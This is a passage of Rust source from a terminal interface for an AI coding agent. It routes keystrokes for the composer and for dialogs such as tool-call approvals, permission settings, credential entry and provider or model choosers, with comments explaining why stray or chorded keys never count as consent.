fn chorded(key: KeyEvent) -> bool {
    !key.modifiers.difference(KeyModifiers::SHIFT).is_empty()
}

/// Sends one keystroke to whatever owns the keyboard.
fn route_key(key: KeyEvent, view: &mut ViewState) -> Outcome {
    if let Some(outcome) = handle_global_key(key, view) {
        return outcome;
    }
    let modal = view.active_modal();
    // Shift+Tab still opens permissions from the composer or an approval. Inside any other
    // dialog it is backwards navigation, not a hidden permission change.
    if shift_tab(key) && !chorded(key) && matches!(modal, None | Some(Modal::Approval)) {
        return Outcome::OpenPermissions;
    }
    if let Some(modal) = modal {
        return handle_modal_key(modal, key, view);
    }
    // A running search rewrites what every key means: the composer is showing a match
    // rather than the reader's own text, so typing extends the *query* and the keys that
    // would normally edit the prompt end the search instead. Routing it before anything
    // else keeps the two meanings from being interleaved.
    if view.input.is_searching() {
        return handle_search_key(key, view);
    }
    // A queued prompt being edited takes the keys that end the edit — Enter saves and Esc
    // cancels — and lets every other key through, because the composer *is* the editor.
    // The overlay is the other half: while it is up the keyboard belongs to the queue, as
    // the approval dialog's does, and every key means something about it or nothing.
    if view.queue_editor.is_some() {
        if let Some(outcome) = handle_queue_edit_key(key, view) {
            return outcome;
        }
    } else if view.queue_open {
        return handle_queue_key(key, view);
    }
    // A mention menu takes the four keys that mean something about it — Tab to complete, the
    // arrows to choose, Esc to close — and lets everything else through, because the composer is
    // still the thing being typed into: a completion that swallowed the keyboard would make
    // narrowing a query impossible.
    if view.mention_open()
        && let Some(outcome) = handle_mention_key(key, view)
    {
        return outcome;
    }
    if key.modifiers.contains(KeyModifiers::CONTROL) {
        return handle_control_key(key, view);
    }
    handle_plain_key(key, view)
}

/// Global copy and exit are never swallowed by a modal or mistaken for consent.
fn handle_global_key(key: KeyEvent, view: &ViewState) -> Option<Outcome> {
    if key.code == KeyCode::F(9) {
        return Some(Outcome::Quit);
    }
    if quit_key(key) {
        return Some(Outcome::Quit);
    }
    let shifted_control = key
        .modifiers
        .contains(KeyModifiers::CONTROL | KeyModifiers::SHIFT);
    let text = match key.code {
        KeyCode::F(6) => Some(
            view.dialog_text()
                .unwrap_or_else(|| view.screen_text_for_copy()),
        ),
        KeyCode::F(7) => Some(view.auth_url.clone()),
        KeyCode::F(8) => Some(view.auth_code.clone()),
        KeyCode::Char('c' | 'C') if shifted_control => Some(
            view.dialog_text()
                .unwrap_or_else(|| view.screen_text_for_copy()),
        ),
        KeyCode::Char('u' | 'U') if shifted_control => Some(view.auth_url.clone()),
        KeyCode::Char('y' | 'Y') if shifted_control => Some(view.auth_code.clone()),
        _ => None,
    };
    if let Some(text) = text {
        return Some(Outcome::CopyText(text));
    }
    copy_key(key).then_some(Outcome::Copy)
}

/// Whether a key is a global quit request; modifiers do not turn a letter into consent.
fn quit_key(key: KeyEvent) -> bool {
    key.modifiers.contains(KeyModifiers::CONTROL)
        && matches!(key.code, KeyCode::Char('q' | 'Q' | 'd' | 'D'))
}

/// Routes input through the same active-modal priority the renderer uses.
fn handle_modal_key(modal: Modal, mut key: KeyEvent, view: &mut ViewState) -> Outcome {
    // A chord is not a plain letter decision, whichever modifier makes it one. Key-entry Alt
    // characters are accepted because international layouts may produce them. Enter is stricter
    // still: Shift+Enter is the composer's newline, so in a dialog it is a key meant for somewhere
    // else, and it decides nothing.
    let typed = modal == Modal::KeyEntry
        && matches!(key.code, KeyCode::Char(_))
        && key
            .modifiers
            .difference(KeyModifiers::SHIFT | KeyModifiers::ALT)
            .is_empty();
    let modified_enter = key.code == KeyCode::Enter && !key.modifiers.is_empty();
    if (chorded(key) && !typed) || modified_enter {
        return Outcome::Continue;
    }
    if key.code == KeyCode::Tab && key.modifiers.contains(KeyModifiers::SHIFT) {
        key.code = KeyCode::BackTab;
    }
    if scroll_modal_key(modal, key, view) {
        return Outcome::Continue;
    }
    match modal {
        Modal::Permissions => handle_permission_key(key, view),
        Modal::Approval => handle_approval_key(key, view),
        Modal::KeyEntry => handle_key_entry_key(key, view),
        Modal::Credential => handle_credential_key(key, view),
        Modal::Authorization => handle_auth_key(key, view),
        Modal::Provider => handle_provider_key(key, view),
        Modal::Context => handle_context_key(key, view),
        Modal::Models => handle_model_key(key, view),
        Modal::Effort => handle_effort_key(key, view),
        Modal::Help => handle_help_key(key, view),
        Modal::Queue => handle_queue_key(key, view),
        Modal::Preview => handle_preview_key(key, view),
        Modal::Clear => handle_clear_key(key, view),
    }
}

/// Page keys read long descriptions without changing the decision or selected item.
fn scroll_modal_key(modal: Modal, key: KeyEvent, view: &mut ViewState) -> bool {
    if modal == Modal::Help {
        return false;
    }
    // The context warning already uses arrows, page keys and Home/End to read its whole impact.
    if modal == Modal::Context
        && view
            .context_dialog
            .as_ref()
            .is_some_and(|it| it.confirming.is_some())
    {
        return false;
    }
    let rows = match key.code {
        KeyCode::PageUp => -PAGE_ROWS,
        KeyCode::PageDown => PAGE_ROWS,
        KeyCode::Home => i32::MIN,
        KeyCode::End => i32::MAX,
        KeyCode::Up
            if matches!(
                modal,
                Modal::Authorization | Modal::Credential | Modal::Preview | Modal::Clear
            ) =>
        {
            -1
        }
        KeyCode::Down
            if matches!(
                modal,
                Modal::Authorization | Modal::Credential | Modal::Preview | Modal::Clear
            ) =>
        {
            1
        }
        _ => return false,
    };
    if modal == Modal::Context {
        if let Some(state) = &mut view.context_dialog {
            let next = i32::from(state.scroll).saturating_add(rows).max(0);
            state.scroll = u16::try_from(next).unwrap_or(u16::MAX);
        }
    } else {
        view.scroll_dialog(rows);
    }
    true
}

/// Routes a key while a mention menu is offered.
///
/// `Some` when the key belonged to the menu and `None` when it did not, so the caller can let every
/// other key — text, movement, the keys that send — reach the composer. That is the difference
/// between this and the two overlays: a menu is attached to a word being typed, and taking the
/// keyboard would stop the word.
fn handle_mention_key(key: KeyEvent, view: &mut ViewState) -> Option<Outcome> {
    let control = key.modifiers.contains(KeyModifiers::CONTROL);
    let alt = key.modifiers.contains(KeyModifiers::ALT);
    let shift = key.modifiers.contains(KeyModifiers::SHIFT);
    match key.code {
        // `Tab` completes. `Enter` deliberately does not: it sends, and a reader who completed a
        // name and pressed Enter meant to send the sentence, not to accept the completion twice.
        KeyCode::Tab if !alt && !shift => {
            let completed = view.accept_mention();
            view.status = if completed {
                String::from("mention completed · Enter sends it")
            } else {
                String::from("nothing to complete")
            };
            Some(Outcome::Continue)
        }
        // The arrows choose, and only while the menu is up: with it closed they are the composer's
        // own keys, which is what keeps history browsing where it was.
        KeyCode::Up => {
            view.mention_up();
            Some(Outcome::Continue)
        }
        KeyCode::Down => {
            view.mention_down();
            Some(Outcome::Continue)
        }
        // `Esc` closes the menu rather than stopping the turn: the word is still being typed, and
        // the key that dismisses a completion should not also be the key that interrupts.
        KeyCode::Esc => {
            view.close_mentions();
            Some(Outcome::Continue)
        }
        KeyCode::Char('?') if control => {
            // `Ctrl+?` is not a key this interface binds, but a terminal reports `Ctrl+Backspace`
            // and a few others as control characters that land here; nothing to do either way.
            Some(Outcome::Continue)
        }
        _ => None,
    }
}

/// Offers the files that answer the mention under the caret, or closes the menu.
///
/// The walk is cached and re-made whenever a mention *starts*, so a file the agent has just written
/// is offered: a list computed once per session would quietly go stale in exactly a coding session,
/// which is where mentions are used.
fn refresh_mentions(
    view: &mut ViewState,
    files: &mut Option<Vec<String>>,
    workspace: Option<&str>,
) {
    let Some(mention) = view.mention() else {
        view.close_mentions();
        // Forgotten rather than kept, so the next `@` walks again and sees what has changed.
        *files = None;
        return;
    };
    if files.is_none() {
        *files = workspace.map(|root| crate::mentions::list(Path::new(root)));
    }
    let candidates = files.as_ref().map_or_else(Vec::new, |all| {
        crate::mentions::matches(all, &mention.query, usize::from(MENTION_SHOWN))
    });
    view.show_mentions(candidates);
}

/// Whether a key is Shift+Tab, however the terminal spells it.
///
/// `BackTab` is the ordinary spelling and `Tab` with Shift held is what a terminal speaking an
/// enhanced keyboard protocol may send instead. A bare `Tab` is not the key — it is the composer's
/// own key and stays one.
fn shift_tab(key: KeyEvent) -> bool {
    matches!(key.code, KeyCode::BackTab)
        || (matches!(key.code, KeyCode::Tab) && key.modifiers.contains(KeyModifiers::SHIFT))
}

/// Whether a key is `Ctrl+C`, however the terminal spells it.
///
/// Both cases, because a terminal that reports modifiers reports the *character* its modifier state
/// produces: with Caps Lock on, `Ctrl+C` arrives as `Char('C')` with CONTROL. Matching only the
/// lowercase form is how this interface once became impossible to leave.
fn copy_key(key: KeyEvent) -> bool {
    key.modifiers.contains(KeyModifiers::CONTROL) && matches!(key.code, KeyCode::Char('c' | 'C'))
}

/// Routes a key while the permission dialog is open.
///
/// A movement key or a decision, and nothing else: this is a dialogue about one setting, and every
/// other key does nothing rather than reaching the composer behind it. The digits are the
/// shortcut — a reader who knows which of the three they want should not have to walk to it — and
/// both Tab directions move, so the key that opened the dialog walks it.
fn handle_permission_key(key: KeyEvent, view: &mut ViewState) -> Outcome {
    match key.code {
        KeyCode::Esc => view.close_permissions(),
        KeyCode::Enter => {
            // Closed before the answer leaves, so a reader cannot press Enter twice and have the
            // second press land on a state they never looked at.
            let chosen = view.selected_permission();
            view.close_permissions();
            return Outcome::SetApproval(chosen);
        }
        // Tab moves forward and Shift+Tab backward, matching ordinary keyboard navigation.
        KeyCode::Up | KeyCode::Char('k') | KeyCode::BackTab => view.permission_up(),
        KeyCode::Down | KeyCode::Char('j') | KeyCode::Tab => {
            view.permission_down();
        }
        KeyCode::Char(digit @ '1'..='3') => {
            let position = usize::from(digit as u8).saturating_sub(usize::from(b'1'));
            let _ = view.permission_select(position);
        }
        _ => {}
    }
    Outcome::Continue
}

/// Routes the context dialog's keys. Enter opens the warning, but only `y` confirms it.
fn handle_context_key(key: KeyEvent, view: &mut ViewState) -> Outcome {
    use crate::context::{ContextChoice, ContextDialog};
    // Only an unmodified (or Shift-produced) letter is a decision. In particular Ctrl+Y is
    // the composer's yank, not a yes hidden behind the warning. Copy is handled before this.
    if key
        .modifiers
        .intersects(KeyModifiers::CONTROL | KeyModifiers::ALT)
    {
        return if key.modifiers.contains(KeyModifiers::CONTROL)
            && matches!(key.code, KeyCode::Char('q' | 'Q' | 'd' | 'D'))
        {
            Outcome::Quit
        } else {
            Outcome::Continue
        };
    }
    let Some(dialog) = view.context_dialog.as_mut() else {
        return Outcome::Continue;
    };
    if let Some(choice) = dialog.confirming {
        match key.code {
            KeyCode::Esc | KeyCode::Char('n' | 'N') => view.context_dialog = None,
            KeyCode::Char('y' | 'Y') if !view.context_asked => {
                view.context_dialog = None;
                return Outcome::SetContext(match choice {
                    ContextChoice::Legacy => ContextAction::Legacy,
                    ContextChoice::Managed => ContextAction::Managed,
                    ContextChoice::Reset => ContextAction::Reset,
                });
            }
            KeyCode::Up | KeyCode::Char('k') => dialog.scroll = dialog.scroll.saturating_sub(1),
            KeyCode::Down | KeyCode::Char('j') => dialog.scroll = dialog.scroll.saturating_add(1),
            KeyCode::PageUp => dialog.scroll = dialog.scroll.saturating_sub(8),
            KeyCode::PageDown => dialog.scroll = dialog.scroll.saturating_add(8),
            KeyCode::Home => dialog.scroll = 0,
            KeyCode::End => dialog.scroll = u16::MAX,
            _ => {}
        }
    } else {
        match key.code {
            KeyCode::Esc => view.context_dialog = None,
            KeyCode::Enter => {
                dialog.confirming = Some(dialog.selected());
                dialog.scroll = 0;
            }
            KeyCode::Up | KeyCode::Char('k') | KeyCode::BackTab => {
                dialog.selection = if dialog.selection == 0 {
                    2
                } else {
                    dialog.selection.saturating_sub(1)
                };
            }
            KeyCode::Down | KeyCode::Char('j') | KeyCode::Tab => {
                dialog.selection = if dialog.selection == 2 {
                    0
                } else {
                    dialog.selection.saturating_add(1)
                };
            }
            KeyCode::Char(digit @ '1'..='3') => {
                dialog.selection = usize::from(digit as u8).saturating_sub(usize::from(b'1'));
            }
            _ => {}
        }
        if let Some(dialog) = &view.context_dialog {
            assert!(dialog.selection < ContextDialog::CHOICES.len());
        }
    }
    Outcome::Continue
}

/// Routes a key while the model selector is open.
///
/// A movement key or a decision, and nothing else: the reader is choosing from the list the
/// agent offered, and every other key does nothing rather than reaching the composer behind the
/// selector. The digits are the shortcut — a reader who knows which model they want should not
/// have to walk to it — and both Tab directions move, so the key that opened the list walks it.
fn handle_model_key(key: KeyEvent, view: &mut ViewState) -> Outcome {
    match key.code {
        KeyCode::Esc => view.close_models(),
        KeyCode::Enter => {
            // Closed before the switch leaves, so a reader cannot press Enter twice and have
            // the second press land on a model they never looked at.
            let chosen = view.selected_model();
            view.close_models();
            if let Some(chosen) = chosen {
                return Outcome::SetModel(Some(chosen));
            }
        }
        KeyCode::Up | KeyCode::Char('k') | KeyCode::BackTab => view.model_up(),
        KeyCode::Down | KeyCode::Char('j') | KeyCode::Tab => view.model_down(),
        KeyCode::Char(digit @ '1'..='9') => {
            let position = usize::from(digit as u8).saturating_sub(usize::from(b'1'));
            let _ = view.model_select(position);
        }
        _ => {}
    }
    Outcome::Continue
}

/// Routes a key while the effort chooser is open.
///
/// The same vocabulary as the model selector, over the steps the current model takes: move,
/// choose, cancel, and nothing else reaching the composer behind it.
fn handle_effort_key(key: KeyEvent, view: &mut ViewState) -> Outcome {
    match key.code {
        KeyCode::Esc => view.close_efforts(),
        KeyCode::Enter => {
            // Closed before the choice leaves, so a reader cannot press Enter twice and have the
            // second press land on a step they never looked at.
            let chosen = view.selected_effort();
            view.close_efforts();
            if let Some(chosen) = chosen {
                return Outcome::SetEffort(chosen);
            }
        }
        KeyCode::Up | KeyCode::Char('k') | KeyCode::BackTab => view.effort_up(),
        KeyCode::Down | KeyCode::Char('j') | KeyCode::Tab => view.effort_down(),
        KeyCode::Char(digit @ '1'..='9') => {
            let position = usize::from(digit as u8).saturating_sub(usize::from(b'1'));
            let _ = view.effort_select(position);
        }
        _ => {}
    }
    Outcome::Continue
}

/// Routes a key while the provider chooser is open.
///
/// The model selector's vocabulary over the provider-and-plan rows, with one difference: a refused
/// row is a row that says why rather than one that switches, so `Enter` on it is a sentence rather
/// than a request.
fn handle_provider_key(key: KeyEvent, view: &mut ViewState) -> Outcome {
    match key.code {
        KeyCode::Esc => view.close_providers(),
        KeyCode::Enter => {
            let choice = view.selected_choice();
            view.close_providers();
            if let Some(choice) = choice {
                if let Some(refusal) = choice.refused {
                    view.status = format!("{} is unavailable: {refusal}", choice.label);
                } else {
                    return Outcome::SetProvider {
                        provider: choice.provider,
                        plan: choice.plan,
                    };
                }
            }
        }
        KeyCode::Up | KeyCode::Char('k') | KeyCode::BackTab => view.provider_up(),
        KeyCode::Down | KeyCode::Char('j') | KeyCode::Tab => {
            view.provider_down();
        }
        KeyCode::Char(digit @ '1'..='9') => {
            let position = usize::from(digit as u8).saturating_sub(usize::from(b'1'));
            let _ = view.provider_select(position);
        }
        _ => {}
    }
    Outcome::Continue
}

/// Routes a key while the "store a key?" question is open.
///
/// A yes and a no, and nothing else: a stray keypress must not open a secret field, so only `y` or
/// `Enter` does, and everything else is a no or does nothing.
fn handle_credential_key(key: KeyEvent, view: &mut ViewState) -> Outcome {
    match key.code {
        KeyCode::Char('y' | 'Y') | KeyCode::Enter => view.open_key_entry(),
        KeyCode::Char('n' | 'N') | KeyCode::Esc => {
            view.close_credential();
            view.pending_switch = None;
            view.status = String::from("the key was not stored");
        }
        _ => {}
    }
    Outcome::Continue
}

/// Routes a key while the masked key field is open.
///
/// Text plus the two keys that end it: `Enter` stores, `Esc` cancels and forgets what was typed.
/// Nothing here is echoed to the transcript.
fn handle_key_entry_key(key: KeyEvent, view: &mut ViewState) -> Outcome {
    let control = key.modifiers.contains(KeyModifiers::CONTROL);
    match key.code {
        KeyCode::Esc => {
            view.close_key_entry();
            view.pending_switch = None;
            view.status = String::from("the key was not stored");
        }
        KeyCode::Enter => {
            let typed = view.take_key();
            let provider = view.credential_provider.clone();
            let plan = view.credential_plan.clone();
            view.close_key_entry();
            if typed.trim().is_empty() {
                view.pending_switch = None;
                view.status = String::from("no key was typed");
            } else if let Some(provider) = provider {
                return Outcome::SetCredential {
                    provider,
                    plan,
                    key: typed,
                };
            }
        }
        KeyCode::Backspace => view.key_pop(),
        KeyCode::Char(character) if !control => view.key_push(character),
        _ => {}
    }
    Outcome::Continue
}

/// Records the answer to an approval question, sends it, and says what it did.
///
/// The question is cleared before the answer leaves, so a reader cannot press `y` twice and have the
/// second press land on whatever question comes next — answers are keyed by id, but the dialog is
/// not.
fn answer_and_report(
    call_id: &str,
    allow: bool,
    always: bool,
    source: &mut dyn SessionSource,
    view: &mut ViewState,
) {
    view.pending_approval = None;
    view.approval_confirming = false;
    view.approval_selection = 0;
    source.answer(call_id, allow, always);
    view.status = match (allow, always) {
        (true, true) => String::from("always allowed; the turn is running"),
        (true, false) => String::from("allowed once; the turn is running"),
        (false, _) => String::from("denied; the model is told"),
    };
}

/// Routes a mouse event, then refreshes the mention menu for the pointer's new place.
///
/// A click moves the caret, and a mention is a property of the text: the refresh is here for the
/// pointer for the same reason it is for the keyboard — a menu raised for a word the caret has left
/// is a menu that answers for something nobody is pointing at any more.
fn handle_pointer(
    mouse: MouseEvent,
    view: &mut ViewState,
    files: &mut Option<Vec<String>>,
    workspace: Option<&str>,
) {
    handle_mouse(mouse, view);
    refresh_mentions(view, files, workspace);
}

/// Routes a key while the authorization prompt is open.
///
/// There is nothing to type and nothing to send — the agent is polling the authorization service —
/// so the only key that does anything hides the note. What it cannot do is lose it: the page and the
/// code stay in the view and are written to the transcript, because a reader who hides the note to
/// read the conversation has not finished authorizing, and the flow may still be waiting on the code
/// they have just stopped looking at.
fn handle_auth_key(key: KeyEvent, view: &mut ViewState) -> Outcome {
    match key.code {
        KeyCode::Esc | KeyCode::Enter | KeyCode::Char('q' | 'Q') => hide_auth(view),
        _ => {}
    }
    Outcome::Continue
}

/// Hides the authorization note, keeping the page and the code within reach.
fn hide_auth(view: &mut ViewState) {
    let instructions = format!(
        "authorize {}: {}; the agent keeps polling, and switches when the service confirms",
        view.auth_label(),
        view.auth_instructions(),
    );
    view.hide_auth();
    view.status = format!("the authorization continues · code {}", view.auth_code);
    view.transcript.push(Entry::notice(instructions));
    view.follow();
}

/// Opens the provider chooser, or says the agent offers none.
fn open_provider_chooser(view: &mut ViewState) {
    view.status = if view.open_providers() {
        String::from("provider: Enter switches, Esc cancels")
    } else {
        String::from("this agent offers no provider to switch to")
    };
}

/// Switches to the provider a named command asked for.
///
/// The name is matched against the choices the agent offered: a provider with several plans is
/// named without one only when it has a single plan, and a refused choice is skipped rather than
/// attempted, so `/provider openai` lands on the first usable plan.
fn switch_provider_named(name: &str, source: &mut dyn SessionSource, view: &mut ViewState) {
    let Some(choice) = view
        .providers
        .iter()
        .find(|choice| choice.provider == name && choice.refused.is_none())
        .cloned()
    else {
        view.status = format!("no such provider: {name}");
        return;
    };
    request_switch(&choice.provider, &choice.plan, source, view);
}

/// Asks the agent to switch provider, remembering what was asked for.
///
/// Remembered because the answer may be "no credential", and the key that follows is filed against
/// exactly this provider and plan.
fn request_switch(
    provider: &str,
    plan: &str,
    source: &mut dyn SessionSource,
    view: &mut ViewState,
) {
    view.status = format!("switching to {provider} · {plan}");
    view.pending_switch = Some((provider.to_owned(), plan.to_owned()));
    source.set_provider(provider, Some(plan));
}

/// Stores a key, then retries the switch it was asked for.
///
/// Both requests leave, in order: the store files the key and the switch that follows sees it. The
/// provider and plan come from what was asked for rather than from the argument, so a key cannot be
/// filed against one provider and applied to another.
fn store_credential(
    provider: &str,
    plan: Option<&str>,
    key: &str,
    source: &mut dyn SessionSource,
    view: &mut ViewState,
) {
    source.set_credential(provider, plan, key);
    view.status = plan.map_or_else(
        || format!("storing a key for {provider}"),
        |plan| format!("storing a key for {provider} · {plan}"),
    );
    if let Some((provider, plan)) = view.pending_switch.clone() {
        source.set_provider(&provider, Some(&plan));
    }
}

/// Answers only the visible approval, with denial selected initially and a second step for grants.
///
/// Nothing but `Esc` is taken until the question has settled — see
/// [`ViewState::approval_takes_keys`] — because the dialog opens over a keyboard that is usually in
/// use, and its answers are letters. `Esc` is let through at once: it only refuses or steps back,
/// and a refusal never needs protecting from.
fn handle_approval_key(key: KeyEvent, view: &mut ViewState) -> Outcome {
    let Some(approval) = view.pending_approval.as_ref() else {
        return Outcome::Continue;
    };
    let call_id = approval.call_id.clone();
    let held = key.code != KeyCode::Esc && !view.approval_takes_keys();
    if view.approval_confirming {
        return confirm_standing_grant(key, call_id, held, view);
    }
    if held {
        hold_approval_key(view);
        return Outcome::Continue;
    }
    let once = |allow| Outcome::Answer {
        call_id,
        allow,
        always: false,
    };
    match key.code {
        KeyCode::Char('n' | 'N') | KeyCode::Esc => return once(false),
        KeyCode::Char('y' | 'Y') => return once(true),
        KeyCode::Char('a' | 'A') => ask_to_confirm_standing_grant(view),
        KeyCode::Up | KeyCode::Left | KeyCode::BackTab => {
            view.approval_selection = view.approval_selection.checked_sub(1).unwrap_or(2);
        }
        KeyCode::Down | KeyCode::Right | KeyCode::Tab => {
            view.approval_selection = view
                .approval_selection
                .saturating_add(1)
                .checked_rem(3)
                .unwrap_or(0);
        }
        KeyCode::Enter => match view.approval_selection {
            0 => return once(false),
            1 => return once(true),
            _ => ask_to_confirm_standing_grant(view),
        },
        // A key that means nothing here is a reader typing rather than answering, so what follows
        // it is held to the same quiet a new question is: `okay` and `today` end in an `a` and a
        // `y`, and after a pause they would otherwise be a standing grant.
        _ => view.unsettle_approval(),
    }
    Outcome::Continue
}

/// Says that a key reached the approval too soon to be an answer.
///
/// Said rather than silent, because a reader who did mean it has to know to press it again.
fn hold_approval_key(view: &mut ViewState) {
    let tool = view
        .pending_approval
        .as_ref()
        .map_or("tool", |approval| approval.tool.as_str());
    view.status = format!(
        "{} · pause, then decide the {tool} call",
        crate::view::HELD_KEY_NOTICE
    );
}

/// Turns the question into the confirmation of a standing grant.
///
/// It is a different question on the same dialog, so it settles afresh: the `y` that confirms has
/// to come after a pause over the warning rather than straight after the `a`, which is what keeps
/// two adjacent letters of a word from being both steps.
const fn ask_to_confirm_standing_grant(view: &mut ViewState) {
    view.approval_confirming = true;
    view.dialog_scroll = 0;
    view.unsettle_approval();
}

/// The second step of a standing grant: `y` gives it, and every other key takes the first step back.
///
/// Withdrawn rather than ignored. A confirmation that waited through any number of other keys for
/// its `y` was two letters of a sentence away from a grant nobody chose; one that ends at the first
/// key that is not `y` has to be asked for again. Withdrawing needs no settling — it only ever
/// refuses — so a `held` key does it too, and the one thing a held key cannot do is confirm.
fn confirm_standing_grant(
    key: KeyEvent,
    call_id: String,
    held: bool,
    view: &mut ViewState,
) -> Outcome {
    if matches!(key.code, KeyCode::Char('y' | 'Y')) {
        if held {
            hold_approval_key(view);
            return Outcome::Continue;
        }
        return Outcome::Answer {
            call_id,
            allow: true,
            always: true,
        };
    }
    view.approval_confirming = false;
    view.approval_selection = 0;
    view.dialog_scroll = 0;
    view.unsettle_approval();
    view.status = String::from("no standing grant was given · the call is still waiting");
    Outcome::Continue
}

/// Routes a key while the key list is open.
///
/// Three things and nothing else: close it, scroll it, or ignore the key. Closing takes the
/// keys that mean "leave what is in front of me" everywhere else in this interface — `Esc` —
/// and the key that opened it, so a reader who pressed `?` to look closes it the same way.
/// Ignoring everything else is what stops a stray `d` from typing into a prompt behind the
/// overlay, and `Ctrl+C` never reaches here: it is the copy key from anywhere.
fn handle_help_key(key: KeyEvent, view: &mut ViewState) -> Outcome {
    match key.code {
        // `Esc` is how a dialogue is left everywhere else in this interface, `Enter` is how one
        // is accepted, and `?` is the key that opened this one. `q` and `Q` are here because the
        // queue overlay closes on them and a reader should not have to remember which overlay
        // they are looking at: `Q` matches because a terminal that reports modifiers may send a
        // capital with Shift held.
        KeyCode::Esc | KeyCode::Enter | KeyCode::Char('?' | 'q' | 'Q') => view.close_help(),
        KeyCode::Up => view.scroll_help(-1),
        KeyCode::Down => view.scroll_help(1),
        KeyCode::PageUp => view.scroll_help(-PAGE_ROWS),
        KeyCode::PageDown => view.scroll_help(PAGE_ROWS),
        KeyCode::Home => view.help_scroll = 0,
        KeyCode::End => view.help_scroll = u16::MAX,
        _ => {}
    }
    Outcome::Continue
}

/// Routes a key while the queue overlay is open.
///
/// The overlay is modal, so this is the whole vocabulary a reader has while it is up:
/// move the selection, edit or remove the selected prompt, or close. Every other key does
/// nothing rather than reaching the composer behind it, which is what stops a stray `d`
/// from typing into a prompt nobody can see.
fn handle_queue_key(key: KeyEvent, view: &mut ViewState) -> Outcome {
    let control = key.modifiers.contains(KeyModifiers::CONTROL);
    let plain = !control && !key.modifiers.contains(KeyModifiers::ALT);
    match key.code {
        // `q` closes, so the key that opened the overlay also closes it — and `Ctrl+Q` is
        // routed before this and leaves the interface, as it does everywhere else.
        KeyCode::Esc | KeyCode::Char('q' | 'Q') => view.close_queue(),
        KeyCode::Up => view.queue_up(),
        KeyCode::Down => view.queue_down(),
        KeyCode::Char('k') if plain => view.queue_up(),
        KeyCode::Char('j') if plain => view.queue_down(),
        KeyCode::Enter => begin_queue_edit(view),
        KeyCode::Char('e') if plain => begin_queue_edit(view),
        KeyCode::Delete => view.remove_queued(),
        KeyCode::Char('d') if plain => view.remove_queued(),
        _ => {}
    }
    Outcome::Continue
}

/// Pulls the selected prompt into the composer and says what the keys now do.
///
/// The status line has to say it, because the composer looks exactly as it does when it is
/// composing something new: without a word there, a reader who pressed Enter by habit
/// would send a prompt they were only looking at.
fn begin_queue_edit(view: &mut ViewState) {
    if view.begin_queue_edit() {
        view.status = String::from("editing a queued prompt · Enter saves · Esc cancels");
    }
}

/// Routes a key while a queued prompt is being edited.
///
/// `Some` when the key belonged to the edit and `None` when it did not, so the caller can
/// let everything else — text, movement, word deletes — reach the composer, which is the
/// editor. Only the two keys that end the edit are intercepted, and Enter is one of them:
/// in every other mode it sends, and here it saves.
fn handle_queue_edit_key(key: KeyEvent, view: &mut ViewState) -> Option<Outcome> {
    let alt = key.modifiers.contains(KeyModifiers::ALT);
    let shift = key.modifiers.contains(KeyModifiers::SHIFT);
    match key.code {
        // Saving on the same key that sends everywhere else: the reader came here to fix a
        // queued prompt, and the thing they want next is for the edit to be kept. `Alt+Enter`
        // and `Shift+Enter` still start a new line, so a multi-line prompt stays editable.
        KeyCode::Enter if !alt && !shift => {
            view.save_queue_edit();
            queue_edit_finished(view);
            Some(Outcome::Continue)
        }
        // Cancelling gives back the draft that was being typed, so looking at a queued
        // prompt costs nothing. `Esc` is the key that leaves a dialogue everywhere else in
        // this interface, and `Ctrl+C` deliberately is not one here: it is the copy key
        // whether the composer is editing a queued prompt or anything else.
        KeyCode::Esc => {
            view.cancel_queue_edit();
            queue_edit_finished(view);
            Some(Outcome::Continue)
        }
        _ => None,
    }
}

/// Routes a key with Control held.
///
/// Its own function for two reasons. These bindings are the ones a terminal is most likely
/// to report oddly — see the note on case below — and they are all one key, one effect,
/// with no fallthrough into text editing, which is what keeps the ordinary handler readable.
fn handle_control_key(key: KeyEvent, view: &mut ViewState) -> Outcome {
    // These match either case, and that is not tidiness. A terminal that reports modifiers
    // reports the *character* its modifier state produces, so with Caps Lock on `Ctrl+Q`
    // arrives as `Char('Q')` with CONTROL. Matching only the lowercase form left the
    // interface impossible to quit and the toggles dead — the same mistake as reading a key
    // without asking what the modifiers did to it.
    //
    // `Ctrl+C` is not here at all: it is [`copy_key`]'s, routed before this, and it copies
    // wherever the reader is.
    match key.code {
        KeyCode::Char('q' | 'Q' | 'd' | 'D') => Outcome::Quit,
        KeyCode::Char('l' | 'L') => {
            view.transcript.clear();
            // The selection was a range of lines the transcript no longer has.
            view.clear_selection();
            Outcome::Continue
        }
        // Verbose output, which is the same toggle the configuration file sets: the
        // one-line form for a reader skimming, the whole call for a reader studying it.
        KeyCode::Char('o' | 'O') => {
            view.toggle_detail();
            // The transcript is re-rendered, so a selection made against the old one is a range of
            // lines that no longer say what they said.
            view.clear_selection();
            Outcome::Continue
        }
        // `Ctrl+V` pastes an image, which a terminal may well have claimed for itself: one that
        // handles paste never sends this key, and the text it pastes instead arrives as ordinary
        // input. A terminal that passes it through reaches here.
        KeyCode::Char('v' | 'V') => Outcome::PasteImage,
        KeyCode::Char('k' | 'K') => {
            view.input.kill_to_end();
            Outcome::Continue
        }
        KeyCode::Char('u' | 'U') => {
            view.input.kill_line();
            Outcome::Continue
        }
        KeyCode::Char('y' | 'Y') => {
            view.input.yank();
            Outcome::Continue
        }
        KeyCode::Char('w' | 'W') => {
            view.input.delete_word();
            Outcome::Continue
        }
        KeyCode::Char('t' | 'T') => {
            view.collapse_tools = !view.collapse_tools;
            view.clear_selection();
            Outcome::Continue
        }
        // `Ctrl+E` rather than `Ctrl+R`: `Ctrl+R` is the reverse history search, which is
        // what it is in every interface that has one, including the one this mirrors.
        KeyCode::Char('e' | 'E') => {
            view.collapse_reasoning = !view.collapse_reasoning;
            view.clear_selection();
            Outcome::Continue
        }
        KeyCode::Char('r' | 'R') => {
            view.input.search_start();
            Outcome::Continue
        }
        // `Ctrl+J` is a line feed, and a line feed is what a terminal sends when
        // `Shift+Enter` is bound to "insert a newline" rather than to a key — which is how
        // Ghostty is configured by default, and why the request for the kitty keyboard
        // protocol does not help there: the terminal is not reporting a key at all, it is
        // typing a character. Ctrl+J has meant "new line" since readline, so this is the
        // same binding twice over rather than a special case.
        KeyCode::Char('j' | 'J') => {
            view.input.insert('\n');
            Outcome::Continue
        }
        // The queue: prompts typed while a turn was running. Opening it when there is
        // nothing queued would draw an empty dialogue, so that case answers on the status
        // line instead — a key should always say what it did.
        KeyCode::Char('p' | 'P') => {
            if !view.open_queue() {
                view.status = String::from("nothing is queued");
            }
            Outcome::Continue
        }
        // A character with Control held is not text. Terminals report control bytes as
        // `Ctrl+<letter>`, so without this arm every unbound control key typed its letter:
        // Ctrl+K inserted a `k`, and Ctrl+H an `h` for what is also backspace.
